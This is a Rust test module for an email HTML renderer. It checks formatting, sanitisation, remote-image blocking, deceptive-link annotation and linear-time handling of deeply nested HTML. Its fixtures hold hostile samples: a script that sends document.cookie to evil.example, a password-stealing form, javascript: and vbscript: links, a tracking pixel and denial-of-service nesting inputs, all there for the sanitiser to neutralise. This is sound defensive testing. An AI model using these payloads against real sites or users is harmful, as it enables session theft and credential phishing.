            <ul><li>one</li><li>two <code>x = 1</code><ul><li>nested</li></ul></li></ul>
            <ol start="3"><li>three</li><li><s>four</s></li></ol>
            <hr>
            <pre>fn main() {
    println!("hi");
}</pre>
            <blockquote><p>quoted <u>text</u></p><blockquote>deeper</blockquote></blockquote>
            <table><tr><td>Total</td><td>$12.00</td></tr><tr><td>Tax</td><td>$1.00</td></tr></table>
            </body></html>"#,
        );
        let b = &body.blocks;
        assert_eq!(
            b[0],
            BodyBlock::Heading {
                level: 1,
                spans: vec![
                    TextSpan::plain("Weekly "),
                    TextSpan {
                        text: "update".into(),
                        italic: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[1],
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hello "),
                    TextSpan {
                        text: "Bob".into(),
                        bold: true,
                        ..Default::default()
                    },
                    TextSpan::plain(",\nsecond line "),
                    TextSpan {
                        text: "the docs".into(),
                        link: Some("https://example.com/x".into()),
                        ..Default::default()
                    },
                    TextSpan::plain("."),
                ]
            }
        );
        assert_eq!(
            b[2],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![TextSpan::plain("one")]
            }
        );
        assert_eq!(
            b[3],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![
                    TextSpan::plain("two "),
                    TextSpan {
                        text: "x = 1".into(),
                        code: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[4],
            BodyBlock::ListItem {
                depth: 2,
                ordinal: None,
                spans: vec![TextSpan::plain("nested")]
            }
        );
        assert_eq!(
            b[5],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(3),
                spans: vec![TextSpan::plain("three")]
            }
        );
        assert_eq!(
            b[6],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(4),
                spans: vec![TextSpan {
                    text: "four".into(),
                    strikethrough: true,
                    ..Default::default()
                }]
            }
        );
        assert_eq!(b[7], BodyBlock::Rule);
        assert_eq!(
            b[8],
            BodyBlock::Preformatted {
                text: "fn main() {\n    println!(\"hi\");\n}".into()
            }
        );
        assert_eq!(
            b[9],
            BodyBlock::Quote {
                depth: 1,
                spans: vec![
                    TextSpan::plain("quoted "),
                    TextSpan {
                        text: "text".into(),
                        underline: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[10],
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        assert_eq!(b[11], para("Total $12.00"));
        assert_eq!(b[12], para("Tax $1.00"));
        assert_eq!(b.len(), 13);
        assert_eq!(body.blocked_remote_images, 0);
    }

    #[test]
    fn active_and_hidden_content_is_dropped() {
        let body = html_to_blocks(
            r#"<p>Visible</p>
            <script>document.location='https://evil.example/'+document.cookie</script>
            <style>@import url(https://evil.example/x.css);</style>
            <iframe src="https://evil.example/frame">frame text</iframe>
            <object data="https://evil.example/o.swf">object text</object>
            <embed src="https://evil.example/e">
            <form action="https://evil.example/steal"><input name="pw" value="x">Enter password<button>Go</button></form>
            <svg><script>alert(1)</script><text>svg text</text></svg>
            <noscript>noscript text</noscript>
            <div style="display:none">preheader padding</div>
            <span style="font-size: 0px">zero size</span>
            <div hidden>hidden attr</div>
            <!-- comment text --><!--[if mso]>mso text<![endif]-->
            <p onclick="alert(1)" style="background:url(https://evil.example/bg.png)">After</p>
            <a href="javascript:alert(1)">js link</a>
            <a href="data:text/html;base64,PHNjcmlwdD4=">data link</a>
            <a href="vbscript:x">vb</a> <a href="  JAVA&#x09;SCRIPT:alert(1)">tab</a>"#,
        );
        let text = body.to_plain_text();
        assert!(text.contains("Visible") && text.contains("After"), "{text}");
        for gone in [
            "evil",
            "cookie",
            "import",
            "frame text",
            "object text",
            "password",
            "Go",
            "svg text",
            "noscript",
            "preheader",
            "zero size",
            "hidden attr",
            "comment",
            "mso",
            "alert",
        ] {
            assert!(!text.contains(gone), "{gone:?} leaked into {text:?}");
        }
        // The link texts stay readable but none of them is a link.
        assert!(text.contains("js link") && text.contains("data link"));
        assert_eq!(all_links(&body), Vec::<String>::new());
        let serialized = serde_json::to_string(&body).unwrap();
        assert!(!serialized.contains("javascript") && !serialized.contains("evil.example"));
        assert_eq!(body.blocked_remote_images, 0);
    }

    #[test]
    fn remote_images_are_never_loaded_only_counted() {
        let body = html_to_blocks(
            r#"<p>Hi</p>
            <img src="https://tracker.example/open.gif?id=42" width="1" height="1">
            <img src="http://cdn.example/banner.png" alt="Spring   sale">
            <img src="//cdn.example/spacer.gif">
            <img src="cid:logo123" alt="Company logo">
            <img src="data:image/png;base64,AAAA">
            <p>Bye</p>"#,
        );
        assert_eq!(body.blocked_remote_images, 3);
        assert_eq!(
            body.blocks,
            vec![
                para("Hi"),
                BodyBlock::ImagePlaceholder {
                    alt: "Spring sale".into()
                },
                BodyBlock::ImagePlaceholder {
                    alt: "Company logo".into()
                },
                BodyBlock::ImagePlaceholder { alt: String::new() },
                para("Bye"),
            ]
        );
        assert!(
            !serde_json::to_string(&body)
                .unwrap()
                .contains("tracker.example")
        );
    }

    #[test]
    fn deceptive_links_show_their_real_target() {
        let body = html_to_blocks(
            r#"<p><a href="https://evil.example/login">https://www.mybank.com/login</a> and
               <a href="https://www.example.com/a">example.com</a> and
               <a href="https://ok.example/">Click here</a></p>"#,
        );
        let text = body.to_plain_text();
        assert!(
            text.contains("https://www.mybank.com/login [https://evil.example/login]"),
            "{text}"
        );
        // Same host (ignoring www.) and non-URL text get no annotation.
        assert!(text.contains("example.com and Click here"), "{text}");
        assert_eq!(all_links(&body).len(), 3);
    }

    #[test]
    fn pathological_documents_do_not_blow_up() {
        let deep = format!("{}deep text{}", "<div>".repeat(5000), "</div>".repeat(5000));
        let body = html_to_blocks(&deep);
        assert_eq!(body.to_plain_text().trim(), "deep text");

        let huge = format!("<p>start</p>{}", "<p>x</p>".repeat(400_000));
        assert!(huge.len() > MAX_INPUT_BYTES);
        let body = html_to_blocks(&huge);
        assert!(body.blocks.len() < 300_000);
        assert_eq!(body.blocks[0], para("start"));

        assert_eq!(html_to_blocks("").blocks, vec![]);
        assert_eq!(html_to_blocks("<<<>>><p").blocks.len(), 1);
        let unclosed = html_to_blocks("<b>bold <i>both <p>para</b> tail");
        assert!(unclosed.to_plain_text().contains("para"));
    }

    #[test]
    fn render_body_prefers_plain_and_falls_back_to_html() {
        let both = MessageBody {
            plain: Some("plain version".into()),
            html: Some("<p>html version</p>".into()),
        };
        assert_eq!(render_body(&both).blocks, vec![para("plain version")]);
        let html_only = MessageBody {
            plain: Some("  \n".into()),
            html: Some("<p>html <b>version</b></p>".into()),
        };
        assert_eq!(render_body(&html_only).to_plain_text(), "html version\n");
        assert_eq!(
            render_body(&MessageBody::default()),
            RenderedBody::default()
        );
    }

    #[test]
    fn zero_width_padding_and_whitespace_are_normalised() {
        let body = html_to_blocks(
            "<p>  a\u{200B}b \n\t c&nbsp;&nbsp;d\u{FEFF}  </p><p>\u{200C}&nbsp;</p>",
        );
        assert_eq!(body.blocks, vec![para("ab c d")]);
    }

    fn plain_text(body: &RenderedBody) -> String {
        body.to_plain_text()
    }

    /// Hostile nesting must cost time proportional to the input. Before the
    /// bounded parse these took 22 s (release) for one megabyte and did not
    /// finish in ten minutes in a debug build.
    #[test]
    fn deeply_nested_html_is_rendered_in_linear_time() {
        let cases: Vec<(&str, String)> = vec![
            (
                "nested divs",
                format!(
                    "{}one-time code 482913{}",
                    "<div>".repeat(200_000),
                    "</div>".repeat(200_000)
                ),
            ),
            (
                "unclosed formatting",
                format!(
                    "{}still readable",
                    "<b><i><u><a href=\"https://x.example/\">".repeat(40_000)
                ),
            ),
            (
                "nested tables",
                format!("{}cell text", "<table><tr><td>".repeat(100_000)),
            ),
            (
                "misnested formatting reopened in every paragraph",
                (0..40_000)
                    .map(|i| format!("<p><b id=x{i}><i id=y{i}>word{i} "))
                    .collect::<String>(),
            ),
            (
                "unclosed spans around blocks",
                format!("{}tail text", "<span><div>".repeat(150_000)),
            ),
            (
                "nested lists",
                format!("{}item", "<ul><li>".repeat(150_000)),
            ),
            (
                "nested blockquotes and fonts",
                format!("{}quoted", "<blockquote><font color=red>".repeat(60_000)),
            ),
        ];
        for (name, html) in cases {
            let started = std::time::Instant::now();
            let body = html_to_blocks(&html);
            let elapsed = started.elapsed();
            // Generous for a loaded debug build; the unbounded parser
            // needed minutes for each of these.
            assert!(
                elapsed < Duration::from_secs(4),
                "{name}: {} bytes took {elapsed:?}",
                html.len()
            );
            let text = plain_text(&body);
            let expected = match name {
                "nested divs" => "one-time code 482913",
                "unclosed formatting" => "still readable",
                "nested tables" => "cell text",
                "misnested formatting reopened in every paragraph" => "word7 ",
                "unclosed spans around blocks" => "tail text",
                "nested lists" => "item",
                _ => "quoted",
            };
            assert!(
                text.contains(expected.trim()),
                "{name}: text lost: {:?}",
                &text[..text.len().min(80)]
            );
            // The fallback yields text only: nothing clickable or stylable
            // that the tree walk did not vet.
            for link in all_links(&body) {
                assert!(
                    link.starts_with("https://") || link.starts_with("mailto:"),
                    "{link}"
                );
            }
        }
    }

    #[test]
    fn the_text_fallback_drops_markup_scripts_and_attribute_urls() {
        let deep = "<div>".repeat(2_000);
        let html = format!(
            "<html><head><title>T</title><style>p{{color:red}}</style></head><body>\
             <!-- a <b>comment</b> -->{deep}\
             <p>Hello&nbsp;&amp; welcome</p><script>alert('x < y')</script>\
             <SCRIPT>second()</ScRiPt>\
             <a href=\"javascript:alert(1)\">click</a> <a href=\"https://evil.example/login\">your bank</a>\
             <img src=\"https://track.example/p.gif\" alt=\"pixel\"><br>Visit https://ok.example/page now\
             <textarea>typed</textarea><td>cell one</td><td>cell two</td> 1 < 2\
             </body></html>"
        );
        let body = html_to_blocks(&html);
        let text = plain_text(&body);
        assert!(text.contains("Hello & welcome"), "{text}");
        assert!(text.contains("click") && text.contains("your bank"));
        assert!(text.contains("cell one") && text.contains("cell two"));
        assert!(text.contains("1 < 2"));
        for gone in [
            "alert",
            "second()",
            "color:red",
            "comment",
            "javascript",
            "evil.example",
            "track.example",
            "typed",
            "<",
            "href",
        ] {
            if gone == "<" {
                assert_eq!(text.matches('<').count(), 1, "{text}");
            } else {
                assert!(!text.contains(gone), "{gone} survived in {text}");
            }
        }
        // Only a URL written out in the text becomes a link.
        assert_eq!(all_links(&body), vec!["https://ok.example/page".to_owned()]);
        assert_eq!(body.blocked_remote_images, 0);
    }

    /// Ordinary mail must not be diverted to the fallback: a deep but
    /// realistic layout and a long flat document keep their structure.
    #[test]
    fn realistic_documents_still_get_the_full_renderer() {
        // 30 nested layout tables (120 elements deep) around a link.
        let nested = format!(
            "{}<a href=\"https://example.com/x\"><b>Open</b></a>{}",
            "<table><tbody><tr><td>".repeat(30),
            "</td></tr></tbody></table>".repeat(30)
        );
        let body = html_to_blocks(&nested);
        assert_eq!(all_links(&body), vec!["https://example.com/x".to_owned()]);

        // A long newsletter: many rows, unclosed <p> and <li>, sloppy <font>.
        let mut long = String::from("<html><body>");
        for i in 0..20_000 {
            long.push_str(&format!(
                "<p>Paragraph {i} with <a href=\"https://example.com/{i}\">link</a><ul><li>one<li><font size=2>two</ul>"
            ));
        }
        assert!(long.len() > 1_500_000);
        let body = html_to_blocks(&long);
        let links = all_links(&body);
        assert!(
            links.len() > 15_000,
            "structure kept: {} links",
            links.len()
        );
        assert!(
            body.blocks
                .iter()
                .any(|b| matches!(b, BodyBlock::ListItem { .. }))
        );

        // Multi-byte text across chunk boundaries is not corrupted.
        let unicode = format!("<p>{}</p>", "héllo wörld — 日本語 ".repeat(2_000));
        let text = plain_text(&html_to_blocks(&unicode));
        assert_eq!(text.matches("héllo wörld — 日本語").count(), 2_000);
        assert!(!text.contains('\u{FFFD}'));
    }
}
